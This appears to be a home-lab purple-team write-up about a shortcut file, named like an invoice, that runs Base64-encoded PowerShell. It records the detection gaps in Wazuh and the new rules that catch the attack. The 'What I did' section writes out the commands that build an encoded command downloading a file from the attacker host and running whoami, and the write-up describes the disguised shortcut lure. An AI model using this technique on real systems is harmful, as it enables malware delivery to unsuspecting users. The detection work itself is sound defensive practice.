# 003: Shortcut file running encoded PowerShell

| | |
| --- | --- |
| Date | 2026-12-28 |
| Attacker | Kali, 192.168.2.84 (Trusted VLAN), serving the payload over HTTP |
| Target | WS01 (Windows 11, domain-joined), a lab user opens a shortcut |
| MITRE ATT&CK | T1204.002: User Execution: Malicious File · T1059.001: PowerShell · T1027: Obfuscated Files or Information · T1105: Ingress Tool Transfer |
| Result | Run 1: download seen, **encoded PowerShell missed**. After new rules: detected at level 12 |

## Setup

- Declared as exercise B in [soc-agents](https://github.com/xcod3/soc-agents) (`test-cases/exercises.md`), so the AI triage knew the window, hosts and techniques.
- Lab → Trusted is blocked by the gateway, so a UniFi allow rule, **"WS01 to Kali"**, lets WS01 fetch the payload.
- The payload is harmless: it downloads a text file and runs `whoami`.

## What I did

```bash
# Kali: build the encoded command and serve the file
echo -n 'iwr -useb http://192.168.2.84:8000/b.txt -o $env:TEMP\b.txt;whoami' | iconv -t UTF-16LE | base64 -w0
python3 -m http.server 8000
```

On WS01, a shortcut (`.lnk`) named like an invoice, whose target is `powershell.exe -enc <that Base64>`. The user double-clicks it.

![The shortcut's Properties: the Target ends in the Base64 command](images/003-1-shortcut.png)

## Run 1: what the SOC saw (built-in rules only)

| Time (PST) | Source | Rule / event | What it shows |
| --- | --- | --- | --- |
| 11:20:05 | Wazuh | 92213, level 15 → IRIS #2650 | PowerShell's `__PSScriptPolicyTest_*.ps1` written to Temp, flagged as an executable dropped where malware goes (T1105). A side effect of every PowerShell start |
| 11:20:07 | Kali | `http.server` log | `GET /b.txt` from WS01: the payload ran |
| 11:29:57 | Wazuh | 92213 ×10 | Merged into #2650 by the triage service's burst dedupe |
| — | — | — | **Nothing for `explorer.exe → powershell.exe -enc`** |

AI triage on #2650: benign true positive (part of the declared exercise), Medium, closed.

### Gaps

1. **The attack itself raised no alert.** Sysmon event 1 (process creation) is a level 0 base rule in Wazuh, and event 4688 (rule 67027) is low level. The encoded command line was logged, but nothing alerted on it.
2. **The only alert was a side effect** (92213), at level 15, which overstates a file that every PowerShell start writes.

## What I changed

New rules in [soc-agents `detections/wazuh/soc-agents-powershell.xml`](https://github.com/xcod3/soc-agents/blob/main/detections/wazuh/soc-agents-powershell.xml):

- **100310, level 10, T1059.001 + T1027:** `powershell.exe` or `pwsh.exe` started with `-e`/`-enc`/`-EncodedCommand` and a long Base64 argument.
- **100311, level 12, T1204.002 + T1059.001 + T1027:** the same, with Explorer, Office, a script host or a PDF reader as the parent: a user opened a file that ran it.

The AI triage also gained a code-checked fact: when Explorer or Office starts a shell, it maps T1204.002.

## Run 2: after the new rules

| Time (PST) | Rule | Level | Reached |
| --- | --- | --- | --- |
| 11:43:43 | **100311** Encoded PowerShell started by explorer.exe | 12 | Wazuh, IRIS #2665, Telegram |
| 11:43:4x | 92213 policy-test file | 15 | IRIS #2666 |

AI triage on #2665: benign true positive (exercise B), Medium, closed, with T1204.002, T1059.001 and T1027.

The Telegram notice, right after a 92213 from the first run:

![Telegram: rule 100311, level 12, on WS01](images/003-6-telegram.jpg)

The Wazuh event: Sysmon event 1, `powershell.exe -enc …` with `explorer.exe` as the parent, run as a lab domain user.

![Wazuh document for rule 100311](images/003-2-wazuh-100311.png)

The alert in IRIS, with the rule's MITRE tags and the full Sysmon log:

![IRIS alert #2665](images/003-3-iris-alert.png)

The Tier 1 triage comment on the alert, from the local model in 21 seconds. The exercise declaration let it match "Exercise B", and the routing policy lowered the severity from High to Medium:

![Triage comment, part 1](images/003-4-iris-triage-1.png)
![Triage comment, part 2: pivot queries, policy corrections and handoff state](images/003-5-iris-triage-2.png)

## Findings

| Finding | Risk | Status |
| --- | --- | --- |
| Process creation is level 0 by default | User-launched malware goes unnoticed | Fixed: rules 100310/100311 |
| PowerShell's policy-test file alerts at level 15 | Noise that looks critical | Open: a candidate for a lower level |
| The triage table showed the model's severity (High) above the policy's correction (Medium) | Confusing to read | Fixed: the table now shows the policy's severity and what the model said (see scenario 004) |
| The triage table labels a local time as UTC | Confusing to read | Open: fix in soc-agents |
| WS01 can reach Kali through an allow rule | A path out of the Lab VLAN | Accepted for exercises; paused otherwise |

## Next

- Lower or suppress 92213 for `__PSScriptPolicyTest_*` files.
- Re-run with the payload in a Word macro (parent `winword.exe`), which 100311 should also catch.
